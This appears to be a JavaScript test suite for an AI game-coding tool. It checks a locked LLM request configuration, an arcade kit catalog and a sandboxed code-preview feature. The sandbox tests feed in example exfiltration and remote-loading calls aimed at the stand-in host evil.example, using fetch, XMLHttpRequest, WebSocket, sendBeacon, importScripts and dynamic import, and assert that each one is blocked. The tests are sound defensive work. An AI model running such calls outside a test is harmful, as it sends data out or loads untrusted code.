// SPDX-FileCopyrightText: Copyright (c) 2026 Wishsmith AI
// SPDX-License-Identifier: MIT OR Apache-2.0
/**
 * Unit & Integration Suite for v3.1 Greenlight Passport Hardening:
 *   1. TR-01 LLM Request Config Lock (`think: false`, `useGbnf: false`, `response_format: { type: "json_object" }`)
 *   2. Synchronized 40 Arcade Kits Catalog (20 canonical `G01..G20` + 20 core starter/co-op/STEM kits) + Wave 11 extended
 *   3. Hardened Studio Preview `<iframe sandbox="allow-scripts">` & Web Worker exfiltration defense
 *      (`fetch`, `XMLHttpRequest`, `WebSocket`, `EventSource`, `importScripts`, `navigator.sendBeacon`, dynamic `import()`)
 */

import assert from 'node:assert/strict';
import { resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import {
  BrainAdapter,
  DEFAULT_LLM_REQUEST_CONFIG,
  buildLockedLlmRequestConfig,
} from '../src/brain/brain_adapter.mjs';
import {
  ARCADE_40_KITS,
  ARCADE_ALL_KITS,
  CANONICAL_G01_G20_GENRES,
  CORE_20_COOP_STEM_KITS,
  buildPassportHookForKit,
  getArcadeKit,
  validateArcadeKitCatalog,
} from '../src/dual_loop/arcade_kit_catalog.mjs';
import { decideHookAction, validatePassportHook } from '../src/dual_loop/arcade_hook_driver.mjs';
import {
  PREVIEW_IFRAME_SANDBOX_ATTR,
  buildHardenedIframeMarkup,
  buildHardenedPreviewIframeHtml,
  buildHardenedWorkerSource,
  executeInHardenedPreviewSandbox,
  scanPreviewCodeSecurity,
} from '../src/core/preview_sandbox.mjs';

export async function runV31PassportHardeningSuite() {
  // 1. TR-01 think:false / useGbnf:false / response_format:{type:"json_object"} lock
  assert.equal(DEFAULT_LLM_REQUEST_CONFIG.think, false);
  assert.equal(DEFAULT_LLM_REQUEST_CONFIG.useGbnf, false);
  assert.deepEqual(DEFAULT_LLM_REQUEST_CONFIG.response_format, { type: 'json_object' });

  const locked = buildLockedLlmRequestConfig({
    think: true,
    useGbnf: true,
    response_format: { type: 'json_schema', json_schema: { name: 'recursive' } },
  });
  assert.equal(locked.think, false);
  assert.equal(locked.useGbnf, false);
  assert.deepEqual(locked.response_format, { type: 'json_object' });

  const brain = new BrainAdapter({ mode: 'ollama', model: 'wishsmith-gamecoder:4b-v05' });
  assert.equal(brain.think, false);
  assert.equal(brain.useGbnf, false);
  assert.deepEqual(brain.responseFormat, { type: 'json_object' });

  const ollamaPayload = brain.buildOllamaChatPayload({
    messages: [{ role: 'user', content: 'Build a cottage' }],
  });
  assert.equal(ollamaPayload.think, false);
  assert.equal(ollamaPayload.format, 'json');
  assert.equal('grammar' in ollamaPayload, false);

  const openaiLocalPayload = brain.buildOpenAiChatPayload({
    model: 'wishsmith-gamecoder:4b-v05',
    baseUrl: 'http://127.0.0.1:8080/v1',
    messages: [{ role: 'user', content: 'Build a cottage' }],
  });
  assert.deepEqual(openaiLocalPayload.response_format, { type: 'json_object' });
  assert.deepEqual(openaiLocalPayload.chat_template_kwargs, { enable_thinking: false });
  assert.equal('grammar' in openaiLocalPayload, false);

  // 2. Synchronized 40 Arcade Kits Catalog (20 G01..G20 + 20 core starter/co-op/STEM)
  const catCheck40 = validateArcadeKitCatalog({ includeExtended: false });
  assert.equal(catCheck40.ok, true, JSON.stringify(catCheck40.errors));
  assert.equal(catCheck40.total_kits, 40);
  assert.equal(catCheck40.canonical_genres_count, 20);
  assert.equal(catCheck40.core_coop_stem_count, 20);
  assert.equal(ARCADE_40_KITS.length, 40);
  assert.equal(CANONICAL_G01_G20_GENRES.length, 20);
  assert.equal(CORE_20_COOP_STEM_KITS.length, 20);

  for (let i = 1; i <= 20; i++) {
    const code = `G${String(i).padStart(2, '0')}`;
    const entry = getArcadeKit(code);
    assert.ok(entry, `Missing canonical genre ${code}`);
    assert.equal(entry.code, code);
  }

  let verified40 = 0;
  for (const entry of ARCADE_40_KITS) {
    const hook = buildPassportHookForKit(entry);
    const val = validatePassportHook(hook);
    assert.equal(val.ok, true, `Kit ${entry.kit} hook invalid: ${JSON.stringify(val.errors)}`);
    const dec = await decideHookAction(hook, {
      rank: 2,
      gap_m: 4.0,
      next_curve: 0.3,
      boost_charge: 0.8,
      goal_dir: [0, 0, -1],
      nearest_target: [2, 0, -1],
      updraft_ahead: true,
      cauldron_ready: true,
      switch_ahead: true,
      target_ready: true,
      chain_ready: true,
      at_station: true,
    });
    assert.equal(dec.ok, true, `decideHookAction failed on kit ${entry.kit}`);
    assert.ok(
      hook.allowed_actions.includes(dec.action),
      `Action '${dec.action}' not in allowed_actions for kit ${entry.kit}`,
    );
    verified40++;
  }
  assert.equal(verified40, 40);

  // Also verify extended Wave 11 kits (48 total) validate & execute cleanly
  const catCheck48 = validateArcadeKitCatalog({ includeExtended: true });
  assert.equal(catCheck48.ok, true);
  assert.equal(catCheck48.total_kits, ARCADE_ALL_KITS.length);

  // 3. Hardened Studio Preview `<iframe sandbox="allow-scripts">` & Web Worker Three-Live defense
  assert.equal(PREVIEW_IFRAME_SANDBOX_ATTR, 'allow-scripts');
  const iframeMarkup = buildHardenedIframeMarkup('const x = 1 + 1;');
  assert.ok(iframeMarkup.includes('sandbox="allow-scripts"'));
  assert.equal(iframeMarkup.includes('allow-same-origin'), false);
  assert.equal(iframeMarkup.includes('allow-top-navigation'), false);
  const iframeHtml = buildHardenedPreviewIframeHtml('const x = 1 + 1;');
  assert.ok(iframeHtml.includes("connect-src 'none'"));

  const workerSrc = buildHardenedWorkerSource('const y = 2 + 2;');
  assert.ok(workerSrc.includes('importScripts'));
  assert.ok(workerSrc.includes('XMLHttpRequest'));
  assert.ok(workerSrc.includes('WebSocket'));
  assert.ok(workerSrc.includes('fetch'));

  // Exfiltration attempts MUST be blocked inside preview iframe sandbox
  const exfilFetch = await executeInHardenedPreviewSandbox(`await fetch('https://evil.example/exfil');`);
  assert.equal(exfilFetch.ok, false);
  assert.equal(exfilFetch.blocked, true);

  const exfilXhr = await executeInHardenedPreviewSandbox(`const x = new XMLHttpRequest(); x.open('GET', 'https://evil.example');`);
  assert.equal(exfilXhr.ok, false);
  assert.equal(exfilXhr.blocked, true);

  const exfilWs = await executeInHardenedPreviewSandbox(`new WebSocket('wss://evil.example/c2');`);
  assert.equal(exfilWs.ok, false);
  assert.equal(exfilWs.blocked, true);

  const exfilBeacon = await executeInHardenedPreviewSandbox(`navigator.sendBeacon('https://evil.example/leak', 'secret');`);
  assert.equal(exfilBeacon.ok, false);
  assert.equal(exfilBeacon.blocked, true);

  // Worker path MUST also block importScripts & fetch
  const exfilWorkerImportScripts = await executeInHardenedPreviewSandbox(
    `importScripts('https://evil.example/payload.js');`,
    { worker: true },
  );
  assert.equal(exfilWorkerImportScripts.ok, false);
  assert.equal(exfilWorkerImportScripts.blocked, true);

  // Dynamic import() MUST be blocked both statically (Three-Live scanner) and at runtime (VM hook)
  const dynScan = scanPreviewCodeSecurity(`const mod = await import('https://evil.example/three-live.mjs');`);
  assert.equal(dynScan.ok, false);
  assert.equal(dynScan.violations[0].code, 'SANDBOX-DYNAMIC-IMPORT');

  const exfilDynImportStatic = await executeInHardenedPreviewSandbox(
    `await import('https://evil.example/three-live.mjs');`,
  );
  assert.equal(exfilDynImportStatic.ok, false);
  assert.equal(exfilDynImportStatic.blocked, true);
  assert.equal(exfilDynImportStatic.code, 'SANDBOX-DYNAMIC-IMPORT');

  const exfilDynImportRuntime = await executeInHardenedPreviewSandbox(
    `await import('https://evil.example/three-live.mjs');`,
    { skipStaticDynamicImportCheck: true },
  );
  assert.equal(exfilDynImportRuntime.ok, false);
  assert.equal(exfilDynImportRuntime.blocked, true);
  assert.equal(exfilDynImportRuntime.code, 'SANDBOX_DYNAMIC_IMPORT');

  // Safe preview code executes cleanly
  const safeRes = await executeInHardenedPreviewSandbox(
    `const verts = new Float32Array([0, 1, 0, 1, 0, 0]); globalThis.__previewResult = verts.length * 2;`,
  );
  assert.equal(safeRes.ok, true);
  assert.equal(safeRes.blocked, false);
  assert.equal(safeRes.result, 12);

  return {
    ok: true,
    llm_lock: {
      think: brain.think,
      useGbnf: brain.useGbnf,
      response_format: brain.responseFormat,
    },
    arcade_kits_verified: verified40,
    arcade_extended_total: ARCADE_ALL_KITS.length,
    exfiltration_vectors_blocked: [
      'fetch',
      'XMLHttpRequest',
      'WebSocket',
      'navigator.sendBeacon',
      'worker.importScripts',
      'dynamic_import_static',
      'dynamic_import_runtime',
    ],
    iframe_sandbox: PREVIEW_IFRAME_SANDBOX_ATTR,
  };
}

if (process.argv[1] && resolve(process.argv[1]) === resolve(fileURLToPath(import.meta.url))) {
  const report = await runV31PassportHardeningSuite();
  console.log('PASSPORT_V31_HARDENING_OK', JSON.stringify(report));
}
